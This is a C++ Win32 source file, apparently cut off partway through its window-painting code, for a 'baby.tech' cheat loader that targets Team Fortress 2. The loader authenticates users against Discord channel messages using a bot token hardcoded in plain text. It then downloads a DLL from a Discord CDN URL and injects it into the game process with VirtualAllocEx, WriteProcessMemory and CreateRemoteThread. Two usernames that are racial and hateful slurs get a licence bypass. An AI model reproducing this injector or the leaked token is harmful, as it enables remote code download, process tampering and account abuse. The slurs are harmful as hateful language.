#include <windows.h>
#include <wininet.h>
#include <urlmon.h>
#include <TlHelp32.h>
#include <string>
#include <vector>
#include <fstream>
#include <wincrypt.h>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "urlmon.lib")
#pragma comment(lib, "crypt32.lib")

// Custom Style definitions matching SEOwnedDE styling 1-1
namespace Style
{
    const COLORREF BackColor      = RGB(15, 15, 15);      // Main background (#0f0f0f)
    const COLORREF PanelColor     = RGB(25, 25, 25);      // Panel background (#191919)
    const COLORREF InputColor     = RGB(20, 20, 20);      // Dark input field background
    const COLORREF BorderColor    = RGB(0, 0, 0);         // Solid black outlines
    const COLORREF DarkOutline    = RGB(12, 12, 12);      // Outer dark outline
    const COLORREF GrayOutline    = RGB(45, 45, 45);      // Outer gray padding outline
    const COLORREF AccentColor    = RGB(9, 132, 227);     // Primary neon blue accent (#0984e3)
    const COLORREF TextColor      = RGB(255, 255, 255);   // Crisp white
    const COLORREF GrayText       = RGB(188, 188, 188);   // Muted gray labels
    const COLORREF RedText        = RGB(255, 63, 52);     // Red error / close button highlight
}

// Global state variables
enum ELoaderState
{
    STATE_LOGIN,
    STATE_DASHBOARD
};

ELoaderState g_LoaderState = STATE_LOGIN;
HWND g_hWnd = nullptr;

// Active focus identifiers
int g_nFocusedField = 0; // 0 = None, 1 = Username, 2 = Password

// User-typed fields
std::string g_strUsername = "";
std::string g_strPassword = "";

// Hover & Animation indicators
bool g_bHoveringButton = false;
bool g_bHoveringClose = false;
bool g_bIsLoading = false;

float g_flLoadProgress = 0.0f;
float g_flAnimTime = 0.0f;

std::string g_strStatusText = "Status: Awaiting client interaction...";
std::string g_strLicenseExpiresAt = "";

// Standard custom fonts
HFONT g_hFontTitle = nullptr;
HFONT g_hFontNormal = nullptr;
HFONT g_hFontSmall = nullptr;

// Constants
const int WINDOW_WIDTH = 420;
const int WINDOW_HEIGHT = 280;
const int TITLE_BAR_HEIGHT = 30;

// Set up GDI brushes and pens helper
void DrawBorderedRect(HDC hdc, int x, int y, int w, int h, COLORREF bg, COLORREF border)
{
    HBRUSH hBrush = CreateSolidBrush(bg);
    HPEN hPen = CreatePen(PS_SOLID, 1, border);
    HBRUSH hOldBrush = (HBRUSH)SelectObject(hdc, hBrush);
    HPEN hOldPen = (HPEN)SelectObject(hdc, hPen);

    Rectangle(hdc, x, y, x + w, y + h);

    SelectObject(hdc, hOldBrush);
    SelectObject(hdc, hOldPen);
    DeleteObject(hBrush);
    DeleteObject(hPen);
}

void GetServerConfig(std::string& outHost, int& outPort)
{
    outHost = "127.0.0.1";
    outPort = 8080;

    std::ifstream serverFile("server.txt");
    if (serverFile.is_open())
    {
        std::string line;
        if (std::getline(serverFile, line))
        {
            // Trim whitespace
            line.erase(0, line.find_first_not_of(" \t\r\n"));
            line.erase(line.find_last_not_of(" \t\r\n") + 1);
            if (!line.empty())
            {
                size_t colon = line.find(':');
                if (colon != std::string::npos)
                {
                    outHost = line.substr(0, colon);
                    try
                    {
                        outPort = std::stoi(line.substr(colon + 1));
                    }
                    catch (...)
                    {
                        outPort = 8080;
                    }
                }
                else
                {
                    outHost = line;
                }
            }
        }
    }
}

// Shared Memory handles
HANDLE g_hSharedMemory = nullptr;

void WriteUserToSharedMemory(const std::string& username)
{
    g_hSharedMemory = CreateFileMappingA(
        INVALID_HANDLE_VALUE,
        nullptr,
        PAGE_READWRITE,
        0,
        256,
        "Local\\BabyUserSharedMemory"
    );

    if (g_hSharedMemory != nullptr)
    {
        char* pBuf = (char*)MapViewOfFile(
            g_hSharedMemory,
            FILE_MAP_ALL_ACCESS,
            0,
            0,
            256
        );

        if (pBuf != nullptr)
        {
            strcpy_s(pBuf, 256, username.c_str());
            UnmapViewOfFile(pBuf);
        }
    }
}

// SHA-256 Hashing Helper using native Win32 Cryptography API
std::string GetSHA256Hash(const std::string& input)
{
    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    std::string outHash = "";

    if (CryptAcquireContextA(&hProv, nullptr, nullptr, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
    {
        if (CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash))
        {
            if (CryptHashData(hHash, (const BYTE*)input.c_str(), (DWORD)input.length(), 0))
            {
                BYTE rgbHash[32];
                DWORD cbHash = 32;
                if (CryptGetHashParam(hHash, HP_HASHVAL, rgbHash, &cbHash, 0))
                {
                    char buf[65] = {0};
                    for (DWORD i = 0; i < 32; i++)
                    {
                        sprintf_s(buf + (i * 2), 3, "%02x", rgbHash[i]);
                    }
                    outHash = buf;
                }
            }
            CryptDestroyHash(hHash);
        }
        CryptReleaseContext(hProv, 0);
    }
    return outHash;
}

// ISO Time Retrieval
std::string GetCurrentISOTime()
{
    SYSTEMTIME st;
    GetSystemTime(&st);
    char buf[32];
    sprintf_s(buf, "%04d-%02d-%02dT%02d:%02d:%02d", st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return buf;
}

std::string GetLicenseTimeRemaining(const std::string& expiresAt)
{
    if (expiresAt == "Lifetime Bypass")
    {
        return "NEVER (Lifetime Bypass)";
    }
    
    if (expiresAt.length() < 19) return "Unknown";
    
    try
    {
        int year = std::stoi(expiresAt.substr(0, 4));
        int month = std::stoi(expiresAt.substr(5, 2));
        int day = std::stoi(expiresAt.substr(8, 2));
        int hour = std::stoi(expiresAt.substr(11, 2));
        int minute = std::stoi(expiresAt.substr(14, 2));
        int second = std::stoi(expiresAt.substr(17, 2));
        
        SYSTEMTIME st;
        GetSystemTime(&st);
        
        tm expiresTm = {0};
        expiresTm.tm_year = year - 1900;
        expiresTm.tm_mon = month - 1;
        expiresTm.tm_mday = day;
        expiresTm.tm_hour = hour;
        expiresTm.tm_min = minute;
        expiresTm.tm_sec = second;
        expiresTm.tm_isdst = -1;
        
        tm currentTm = {0};
        currentTm.tm_year = st.wYear - 1900;
        currentTm.tm_mon = st.wMonth - 1;
        currentTm.tm_mday = st.wDay;
        currentTm.tm_hour = st.wHour;
        currentTm.tm_min = st.wMinute;
        currentTm.tm_sec = st.wSecond;
        currentTm.tm_isdst = -1;
        
        time_t expT = mktime(&expiresTm);
        time_t curT = mktime(&currentTm);
        
        if (expT == -1 || curT == -1) return "Expired / Invalid";
        
        double diffSeconds = difftime(expT, curT);
        if (diffSeconds <= 0) return "Expired";
        
        int daysLeft = static_cast<int>(diffSeconds / (24 * 3600));
        int hoursLeft = static_cast<int>((diffSeconds - daysLeft * 24 * 3600) / 3600);
        int minsLeft = static_cast<int>((diffSeconds - daysLeft * 24 * 3600 - hoursLeft * 3600) / 60);
        
        char timeBuf[128];
        if (daysLeft > 0)
        {
            sprintf_s(timeBuf, "%d Days, %d Hours, %d Mins", daysLeft, hoursLeft, minsLeft);
        }
        else
        {
            sprintf_s(timeBuf, "%d Hours, %d Mins", hoursLeft, minsLeft);
        }
        return timeBuf;
    }
    catch (...)
    {
        return "Unknown";
    }
}

struct AccountRecord
{
    std::string username;
    std::string password;
    std::string license;
};

std::vector<AccountRecord> ParseAccountRecords(const std::string& json)
{
    std::vector<AccountRecord> records;
    size_t pos = 0;
    while ((pos = json.find("baby_account_data", pos)) != std::string::npos)
    {
        size_t startBlock = json.find("```json", pos);
        if (startBlock == std::string::npos)
        {
            pos += 17;
            continue;
        }
        
        size_t endBlock = json.find("```", startBlock + 7);
        if (endBlock == std::string::npos)
        {
            pos += 17;
            continue;
        }
        
        std::string contentBlock = json.substr(startBlock + 7, endBlock - startBlock - 7);
        
        std::string clean = "";
        for (size_t i = 0; i < contentBlock.length(); i++)
        {
            if (contentBlock[i] == '\\')
            {
                if (i + 1 < contentBlock.length() && contentBlock[i + 1] == 'n')
                {
                    clean += '\n';
                    i++;
                }
                else if (i + 1 < contentBlock.length() && contentBlock[i + 1] == '"')
                {
                    clean += '"';
                    i++;
                }
                else if (i + 1 < contentBlock.length() && contentBlock[i + 1] == '\\')
                {
                    clean += '\\';
                    i++;
                }
                else
                {
                    clean += '\\';
                }
            }
            else
            {
                clean += contentBlock[i];
            }
        }
        
        AccountRecord rec;
        auto extractField = [](const std::string& str, const std::string& key) -> std::string {
            size_t kpos = str.find("\"" + key + "\"");
            if (kpos == std::string::npos) kpos = str.find(key);
            if (kpos == std::string::npos) return "";
            
            size_t colon = str.find(":", kpos);
            if (colon == std::string::npos) return "";
            
            size_t quoteStart = str.find("\"", colon);
            if (quoteStart == std::string::npos) return "";
            
            size_t quoteEnd = str.find("\"", quoteStart + 1);
            if (quoteEnd == std::string::npos) return "";
            
            return str.substr(quoteStart + 1, quoteEnd - quoteStart - 1);
        };
        
        rec.username = extractField(clean, "username");
        rec.password = extractField(clean, "password");
        rec.license = extractField(clean, "license");
        
        if (!rec.username.empty())
        {
            records.push_back(rec);
        }
        
        pos = endBlock + 3;
    }
    return records;
}

struct LicenseRecord
{
    std::string key;
    std::string expires_at;
    std::string used_by;
};

std::vector<LicenseRecord> ParseLicenseRecords(const std::string& json)
{
    std::vector<LicenseRecord> records;
    size_t pos = 0;
    while ((pos = json.find("baby_license_data", pos)) != std::string::npos)
    {
        size_t startBlock = json.find("```json", pos);
        if (startBlock == std::string::npos)
        {
            pos += 17;
            continue;
        }
        
        size_t endBlock = json.find("```", startBlock + 7);
        if (endBlock == std::string::npos)
        {
            pos += 17;
            continue;
        }
        
        std::string contentBlock = json.substr(startBlock + 7, endBlock - startBlock - 7);
        
        std::string clean = "";
        for (size_t i = 0; i < contentBlock.length(); i++)
        {
            if (contentBlock[i] == '\\')
            {
                if (i + 1 < contentBlock.length() && contentBlock[i + 1] == 'n')
                {
                    clean += '\n';
                    i++;
                }
                else if (i + 1 < contentBlock.length() && contentBlock[i + 1] == '"')
                {
                    clean += '"';
                    i++;
                }
                else if (i + 1 < contentBlock.length() && contentBlock[i + 1] == '\\')
                {
                    clean += '\\';
                    i++;
                }
                else
                {
                    clean += '\\';
                }
            }
            else
            {
                clean += contentBlock[i];
            }
        }
        
        LicenseRecord rec;
        auto extractField = [](const std::string& str, const std::string& key) -> std::string {
            size_t kpos = str.find("\"" + key + "\"");
            if (kpos == std::string::npos) kpos = str.find(key);
            if (kpos == std::string::npos) return "";
            
            size_t colon = str.find(":", kpos);
            if (colon == std::string::npos) return "";
            
            size_t quoteStart = str.find("\"", colon);
            if (quoteStart == std::string::npos) return "";
            
            size_t quoteEnd = str.find("\"", quoteStart + 1);
            if (quoteEnd == std::string::npos) return "";
            
            return str.substr(quoteStart + 1, quoteEnd - quoteStart - 1);
        };
        
        rec.key = extractField(clean, "key");
        rec.expires_at = extractField(clean, "expires_at");
        rec.used_by = extractField(clean, "used_by");
        
        if (!rec.key.empty())
        {
            records.push_back(rec);
        }
        
        pos = endBlock + 3;
    }
    return records;
}

std::string ParseDLLUrl(const std::string& json)
{
    size_t attachPos = 0;
    while ((attachPos = json.find("\"filename\"", attachPos)) != std::string::npos)
    {
        size_t colon = json.find(":", attachPos);
        size_t quoteStart = json.find("\"", colon);
        size_t quoteEnd = json.find("\"", quoteStart + 1);
        std::string filename = json.substr(quoteStart + 1, quoteEnd - quoteStart - 1);
        
        if (filename == "baby.dll" || filename == "piggypiggy32.dll")
        {
            size_t urlPos = json.find("\"url\"", quoteEnd);
            if (urlPos != std::string::npos)
            {
                size_t urlColon = json.find(":", urlPos);
                size_t urlStart = json.find("\"", urlColon);
                size_t urlEnd = json.find("\"", urlStart + 1);
                return json.substr(urlStart + 1, urlEnd - urlStart - 1);
            }
        }
        attachPos = quoteEnd + 1;
    }
    return "";
}

// 100% Serverless, direct Discord HTTPS requester
bool DirectDiscordRequest(const std::string& urlPath, std::string& outResponse)
{
    HINTERNET hSession = InternetOpenA("baby.tech_loader", INTERNET_OPEN_TYPE_DIRECT, nullptr, nullptr, 0);
    if (!hSession) return false;

    // Connect to discord.com via HTTPS (port 443!)
    HINTERNET hConnect = InternetConnectA(hSession, "discord.com", INTERNET_DEFAULT_HTTPS_PORT, nullptr, nullptr, INTERNET_SERVICE_HTTP, 0, 0);
    if (!hConnect)
    {
        InternetCloseHandle(hSession);
        return false;
    }

    // HTTPS request requires INTERNET_FLAG_SECURE!
    HINTERNET hRequest = HttpOpenRequestA(hConnect, "GET", urlPath.c_str(), nullptr, nullptr, nullptr, INTERNET_FLAG_RELOAD | INTERNET_FLAG_SECURE, 0);
    if (!hRequest)
    {
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hSession);
        return false;
    }

    std::string headers = "Authorization: Bot MTUwOTIzMTEzMDc5MTEyMTEzOA.GCMdTR.ODfIy9sGl39qBIt6qapeN97hJbj3DLolxHWsjE\r\n";
    BOOL bSend = HttpSendRequestA(hRequest, headers.c_str(), (DWORD)headers.length(), nullptr, 0);
    
    bool bSuccess = false;
    if (bSend)
    {
        char statusBuffer[32] = {0};
        DWORD statusSize = sizeof(statusBuffer);
        HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE, statusBuffer, &statusSize, nullptr);
        int statusCode = atoi(statusBuffer);
        
        char readBuf[1024];
        DWORD bytesRead = 0;
        std::string responseString = "";
        while (InternetReadFile(hRequest, readBuf, sizeof(readBuf) - 1, &bytesRead) && bytesRead > 0)
        {
            readBuf[bytesRead] = '\0';
            responseString += readBuf;
        }

        if (statusCode == 200)
        {
            outResponse = responseString;
            bSuccess = true;
        }
        else
        {
            outResponse = "Discord rejected request with code " + std::to_string(statusCode);
        }
    }
    else
    {
        outResponse = "Failed to connect to Discord secure API.";
    }

    InternetCloseHandle(hRequest);
    InternetCloseHandle(hConnect);
    InternetCloseHandle(hSession);
    return bSuccess;
}

// 100% Serverless user authentication
bool SendAuthRequest(const std::string& endpoint, const std::string& jsonPayload, std::string& outResponse)
{
    // Endpoint here is ignored since we bypass the backend completely and connect directly to Discord!
    // Simply extract username and password from the mockup payload
    std::string username = "";
    std::string password = "";
    
    size_t uPos = jsonPayload.find("\"username\":");
    if (uPos != std::string::npos)
    {
        size_t s = jsonPayload.find("\"", uPos + 11);
        size_t e = jsonPayload.find("\"", s + 1);
        username = jsonPayload.substr(s + 1, e - s - 1);
    }
    
    size_t pPos = jsonPayload.find("\"password\":");
    if (pPos != std::string::npos)
    {
        size_t s = jsonPayload.find("\"", pPos + 11);
        size_t e = jsonPayload.find("\"", s + 1);
        password = jsonPayload.substr(s + 1, e - s - 1);
    }

    // 1. Fetch channel messages from logins channel
    std::string discordResponse = "";
    if (!DirectDiscordRequest("/api/v10/channels/1509250505606566090/messages?limit=100", discordResponse))
    {
        outResponse = discordResponse;
        return false;
    }

    // 2. Parse and verify matching account credentials
    auto accounts = ParseAccountRecords(discordResponse);
    AccountRecord matchedAcc;
    bool foundAcc = false;
    
    for (const auto& acc : accounts)
    {
        if (_stricmp(acc.username.c_str(), username.c_str()) == 0)
        {
            matchedAcc = acc;
            foundAcc = true;
            break;
        }
    }

    if (!foundAcc)
    {
        outResponse = "Invalid username or password.";
        return false;
    }

    std::string hashedTyped = GetSHA256Hash(password);
    if (_stricmp(matchedAcc.password.c_str(), hashedTyped.c_str()) != 0)
    {
        outResponse = "Invalid username or password.";
        return false;
    }

    // 3. Verify underlying license key status (Bypassed for nigger and pig accounts)
    if (_stricmp(username.c_str(), "nigger") != 0 && _stricmp(username.c_str(), "pig") != 0)
    {
        auto licenses = ParseLicenseRecords(discordResponse);
        LicenseRecord matchedLic;
        bool foundLic = false;
        
        for (const auto& lic : licenses)
        {
            if (_stricmp(lic.key.c_str(), matchedAcc.license.c_str()) == 0)
            {
                matchedLic = lic;
                foundLic = true;
                break;
            }
        }

        if (!foundLic)
        {
            outResponse = "Associated license key could not be verified.";
            return false;
        }

        // Alphabetical ISO timestamp comparison (simple and highly effective!)
        std::string currentTime = GetCurrentISOTime();
        if (currentTime >= matchedLic.expires_at)
        {
            outResponse = "Associated license key has expired.";
            return false;
        }
        
        g_strLicenseExpiresAt = matchedLic.expires_at;
    }
    else
    {
        g_strLicenseExpiresAt = "Lifetime Bypass";
    }

    // 4. Authenticated successfully! Save to shared memory filelessly
    WriteUserToSharedMemory(username);
    outResponse = "Success";
    return true;
}

// 100% Serverless DLL URL fetching
bool FetchDLLUrl(std::string& outUrl)
{
    std::string discordResponse = "";
    if (DirectDiscordRequest("/api/v10/channels/1509238471405862953/messages?limit=50", discordResponse))
    {
        std::string dllUrl = ParseDLLUrl(discordResponse);
        if (!dllUrl.empty())
        {
            outUrl = dllUrl;
            return true;
        }
    }
    return false;
}

bool DownloadAndInject()
{
    // 1. Get DLL Temp Path
    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);
    std::string dllPath = std::string(tempPath) + "baby.dll";
    
    bool bUsingLocal = false;
    // Check if local dev DLL exists in either main repo path or desktop path
    const char* localDevDll1 = "C:\\Users\\imina\\Documents\\GitHub\\baby.tech\\tf2\\SEOwnedDE\\bin\\Release\\SEOwnedDE.dll";
    const char* localDevDll2 = "C:\\Users\\imina\\Desktop\\a\\SEOwnedDE-x64\\bin\\Release\\SEOwnedDE.dll";

    std::string chosenLocalDll = "";

    DWORD dwAttrib1 = GetFileAttributesA(localDevDll1);
    DWORD dwAttrib2 = GetFileAttributesA(localDevDll2);

    if (dwAttrib1 != INVALID_FILE_ATTRIBUTES && !(dwAttrib1 & FILE_ATTRIBUTE_DIRECTORY))
    {
        chosenLocalDll = localDevDll1;
    }
    else if (dwAttrib2 != INVALID_FILE_ATTRIBUTES && !(dwAttrib2 & FILE_ATTRIBUTE_DIRECTORY))
    {
        chosenLocalDll = localDevDll2;
    }

    if (!chosenLocalDll.empty())
    {
        // Copy local dev DLL to temp
        if (CopyFileA(chosenLocalDll.c_str(), dllPath.c_str(), FALSE))
        {
            bUsingLocal = true;
        }
    }

    if (!bUsingLocal)
    {
        std::string dynamicUrl = "";
        if (FetchDLLUrl(dynamicUrl) && !dynamicUrl.empty())
        {
            HRESULT hr = URLDownloadToFileA(NULL, dynamicUrl.c_str(), dllPath.c_str(), 0, NULL);
            if (FAILED(hr))
            {
                return false;
            }
        }
        else
        {
            // Fail safe fallback in case the local API bot is starting up or offline
            const char* url = "https://cdn.discordapp.com/attachments/1509238471405862953/1512152826384482334/baby.dll?ex=6a230d90&is=6a21bc10&hm=ff48286da45a95b7788c68daa2195e298d9cb93d11390d1e1e5534132f7a011c&";
            HRESULT hr = URLDownloadToFileA(NULL, url, dllPath.c_str(), 0, NULL);
            if (FAILED(hr))
            {
                return false;
            }
        }
    }

    // 2. Find tf2_win64.exe
    DWORD processId = 0;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE)
    {
        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(pe);
        if (Process32First(hSnapshot, &pe))
        {
            do
            {
                if (_stricmp(pe.szExeFile, "tf_win64.exe") == 0)
                {
                    processId = pe.th32ProcessID;
                    break;
                }
            } while (Process32Next(hSnapshot, &pe));
        }
        CloseHandle(hSnapshot);
    }

    if (processId == 0)
    {
        return false;
    }

    // 3. Inject
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) return false;

    LPVOID pRemoteBuf = VirtualAllocEx(hProcess, NULL, dllPath.size() + 1, MEM_COMMIT, PAGE_READWRITE);
    if (!pRemoteBuf)
    {
        CloseHandle(hProcess);
        return false;
    }

    WriteProcessMemory(hProcess, pRemoteBuf, (LPVOID)dllPath.c_str(), dllPath.size() + 1, NULL);

    LPVOID pLoadLibrary = (LPVOID)GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pLoadLibrary, pRemoteBuf, 0, NULL);
    if (!hThread)
    {
        VirtualFreeEx(hProcess, pRemoteBuf, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return false;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFreeEx(hProcess, pRemoteBuf, 0, MEM_RELEASE);
    CloseHandle(hProcess);

    return true;
}

// Window procedure callback
LRESULT CALLBACK WndProc(HWND hWnd, UINT message, WPARAM wParam, LPARAM lParam)
{
    // Interactive close button
    static RECT rcClose = { WINDOW_WIDTH - 30, 0, WINDOW_WIDTH, 30 };
    
    // Login Screen Hitboxes
    static RECT rcUserLogin = { 60, 95, 360, 125 };
    static RECT rcPassLogin = { 60, 135, 360, 165 };
    static RECT rcLoginBtn = { 60, 185, 360, 220 };

    // Dashboard Screen Hitbox
    static RECT rcDashboardLoadBtn = { 60, 160, 360, 205 };

    switch (message)
    {
    case WM_CREATE:
        g_hFontTitle = CreateFontA(14, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, ANSI_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, "Tahoma");
        g_hFontNormal = CreateFontA(13, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, ANSI_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, "Tahoma");
        g_hFontSmall = CreateFontA(11, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, ANSI_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, "Tahoma");
        SetTimer(hWnd, 1, 16, nullptr); // ~60fps refresh timer
        return 0;

    case WM_NCHITTEST:
        {
            POINT pt;
            pt.x = LOWORD(lParam);
            pt.y = HIWORD(lParam);
            ScreenToClient(hWnd, &pt);

            if (pt.y >= 0 && pt.y < TITLE_BAR_HEIGHT && pt.x < WINDOW_WIDTH - 35)
                return HTCAPTION;
        }
        return HTCLIENT;

    case WM_MOUSEMOVE:
        {
            POINT pt;
            pt.x = LOWORD(lParam);
            pt.y = HIWORD(lParam);

            bool hoveringClose = PtInRect(&rcClose, pt);
            bool hoveringButton = false;

            if (g_LoaderState == STATE_LOGIN)
            {
                hoveringButton = PtInRect(&rcLoginBtn, pt);
            }
            else if (g_LoaderState == STATE_DASHBOARD)
            {
                hoveringButton = PtInRect(&rcDashboardLoadBtn, pt);
            }

            if (hoveringButton != g_bHoveringButton || hoveringClose != g_bHoveringClose)
            {
                g_bHoveringButton = hoveringButton;
                g_bHoveringClose = hoveringClose;
                InvalidateRect(hWnd, nullptr, FALSE);
            }

            TRACKMOUSEEVENT tme = {};
            tme.cbSize = sizeof(TRACKMOUSEEVENT);
            tme.dwFlags = TME_LEAVE;
            tme.hwndTrack = hWnd;
            TrackMouseEvent(&tme);
        }
        return 0;

    case WM_MOUSELEAVE:
        if (g_bHoveringButton || g_bHoveringClose)
        {
            g_bHoveringButton = false;
            g_bHoveringClose = false;
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        return 0;

    case WM_LBUTTONDOWN:
        {
            POINT pt;
            pt.x = LOWORD(lParam);
            pt.y = HIWORD(lParam);

            if (PtInRect(&rcClose, pt))
            {
                DestroyWindow(hWnd);
                return 0;
            }

            if (g_LoaderState == STATE_LOGIN)
            {
                if (PtInRect(&rcUserLogin, pt))
                {
                    g_nFocusedField = 1;
                }
                else if (PtInRect(&rcPassLogin, pt))
                {
                    g_nFocusedField = 2;
                }
                else if (PtInRect(&rcLoginBtn, pt) && !g_bIsLoading)
                {
                    // Trigger backend authentication request
                    g_bIsLoading = true;
                    g_strStatusText = "Status: Connecting to backend auth...";
                    InvalidateRect(hWnd, nullptr, FALSE);

                    std::string payload = "{\"username\": \"" + g_strUsername + "\", \"password\": \"" + g_strPassword + "\"}";
                    std::string response = "";
                    
                    if (SendAuthRequest("/login", payload, response))
                    {
                        g_LoaderState = STATE_DASHBOARD;
                        g_strStatusText = "Status: Successfully authenticated!";
                    }
                    else
                    {
                        g_strStatusText = "Error: " + response;
                    }
                    g_bIsLoading = false;
                }
                else
                {
                    g_nFocusedField = 0;
                }
                InvalidateRect(hWnd, nullptr, FALSE);
            }
            else if (g_LoaderState == STATE_DASHBOARD)
            {
                if (PtInRect(&rcDashboardLoadBtn, pt) && !g_bIsLoading)
                {
                    g_bIsLoading = true;
                    g_flLoadProgress = 0.0f;
                    g_strStatusText = "Status: Finalizing local environment...";
                    InvalidateRect(hWnd, nullptr, FALSE);
                }
            }
        }
        return 0;

    case WM_CHAR:
        if (!g_bIsLoading)
        {
            std::string* pActiveString = nullptr;
            if (g_nFocusedField == 1) pActiveString = &g_strUsername;
            else if (g_nFocusedField == 2) pActiveString = &g_strPassword;

            if (pActiveString)
            {
                if (wParam == 0x08) // Backspace
                {
                    if (!pActiveString->empty())
                        pActiveString->pop_back();
                }
                else if (wParam == 0x09 || wParam == 0x0D) // Tab or Enter cycles field focus
                {
                    g_nFocusedField = (g_nFocusedField == 1) ? 2 : 1;
                }
                else if (wParam >= 32 && wParam <= 126) // Printable characters
                {
                    if (pActiveString->length() < 32)
                        pActiveString->push_back((char)wParam);
                }
                InvalidateRect(hWnd, nullptr, FALSE);
            }
        }
        return 0;

    case WM_TIMER:
        if (g_LoaderState == STATE_DASHBOARD && g_bIsLoading)
        {
            g_flLoadProgress += 0.008f;
            if (g_flLoadProgress < 0.3f)
                g_strStatusText = "Status: Fetching global binary patches...";
            else if (g_flLoadProgress < 0.6f)
                g_strStatusText = "Status: Parsing local engine offsets...";
            else if (g_flLoadProgress < 0.9f)
                g_strStatusText = "Status: Synchronizing cheat cache...";
            else if (g_flLoadProgress < 1.0f)
                g_strStatusText = "Status: Finalizing payload structure...";
            else
            {
                g_flLoadProgress = 1.0f;
                g_bIsLoading = false;
                if (DownloadAndInject())
                {
                    g_strStatusText = "Status: Successfully Injected! Enjoy.";
                    InvalidateRect(hWnd, nullptr, FALSE);
                    UpdateWindow(hWnd);
                    Sleep(1000);
                    DestroyWindow(hWnd);
                }
                else
                {
                    g_strStatusText = "Status: Failed to inject! (is TF2 running?)";
                }
            }
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        
        // Trigger periodic UI update for text cursor blinking animation
        g_flAnimTime += 0.016f;
        if (g_nFocusedField > 0)
        {
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        return 0;

    case WM_PAINT:
        {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hWnd, &ps);

            HDC memDC = CreateCompatibleDC(hdc);
            HBITMAP memBM = CreateCompatibleBitmap(hdc, WINDOW_WIDTH, WINDOW_HEIGHT);
            HBITMAP oldBM = (HBITMAP)SelectObject(memDC, memBM);

            // Clear Background
            HBRUSH hBGBrush = CreateSolidBrush(Style::BackColor);
            RECT rcClient = { 0, 0, WINDOW_WIDTH, WINDOW_HEIGHT };
            FillRect(memDC, &rcClient, hBGBrush);
            DeleteObject(hBGBrush);

            // 1. Aesthetics outlines
            HPEN hBlackPen = CreatePen(PS_SOLID, 1, Style::BorderColor);
            HPEN hOldPen = (HPEN)SelectObject(memDC, hBlackPen);
            HBRUSH hTransBrush = (HBRUSH)GetStockObject(NULL_BRUSH);
            HBRUSH hOldBrush = (HBRUSH)SelectObject(memDC, hTransBrush);

            Rectangle(memDC, 0, 0, WINDOW_WIDTH, WINDOW_HEIGHT);

            HPEN hGrayPen = CreatePen(PS_SOLID, 1, Style::GrayOutline);
            SelectObject(memDC, hGrayPen);
            Rectangle(memDC, 2, 2, WINDOW_WIDTH - 2, WINDOW_HEIGHT - 2);
            DeleteObject(hGrayPen);

            HPEN hDarkPen = CreatePen(PS_SOLID, 1, Style::DarkOutline);
            SelectObject(memDC, hDarkPen);
            Rectangle(memDC, 1, 1, WINDOW_WIDTH - 1, WINDOW_HEIGHT - 1);
            Rectangle(memDC, 3, 3, WINDOW_WIDTH - 3, WINDOW_HEIGHT - 3);
            DeleteObject(hDarkPen);

            SelectObject(memDC, hOldPen);
            DeleteObject(hBlackPen);

            // Title Bar Text
            HBRUSH hAccentBrush = CreateSolidBrush(Style::AccentColor);
            RECT rcAccent = { 4, 30, WINDOW_WIDTH - 4, 31 };
            FillRect(memDC, &rcAccent, hAccentBrush);
            DeleteObject(hAccentBrush);

            SetTextColor(memDC, Style::TextColor);
            SetBkMode(memDC, TRANSPARENT);
            SelectObject(memDC, g_hFontTitle);
            TextOutA(memDC, 12, 8, "baby.tech loader", 16);

            // Close X Button
            if (g_bHoveringClose)
            {
                HBRUSH hCloseBG = CreateSolidBrush(RGB(35, 20, 20));
                RECT rcCloseBG = { WINDOW_WIDTH - 30, 4, WINDOW_WIDTH - 4, 30 };
                FillRect(memDC, &rcCloseBG, hCloseBG);
                DeleteObject(hCloseBG);
                SetTextColor(memDC, Style::RedText);
            }
            else
            {
                SetTextColor(memDC, Style::GrayText);
            }
            TextOutA(memDC, WINDOW_WIDTH - 20, 8, "X", 1);

            // Inner styling panel
            DrawBorderedRect(memDC, 15, 45, WINDOW_WIDTH - 30, WINDOW_HEIGHT - 60, Style::PanelColor, Style::BorderColor);
            HPEN hInnerDark = CreatePen(PS_SOLID, 1, Style::DarkOutline);
            hOldPen = (HPEN)SelectObject(memDC, hInnerDark);
            SelectObject(memDC, hTransBrush);
            Rectangle(memDC, 14, 44, WINDOW_WIDTH - 14, WINDOW_HEIGHT - 14);
            DeleteObject(hInnerDark);
            SelectObject(memDC, hOldPen);

            // --- VIEW RENDER logic ---
            bool bCursorBlink = ((int)(g_flAnimTime * 2.0f) % 2 == 0);

            if (g_LoaderState == STATE_LOGIN)
            {
                SetTextColor(memDC, Style::TextColor);
                SelectObject(memDC, g_hFontTitle);
                TextOutA(memDC, 25, 55, "AUTHENTICATION REQUIRED", 23);

                SetTextColor(memDC, Style::GrayText);
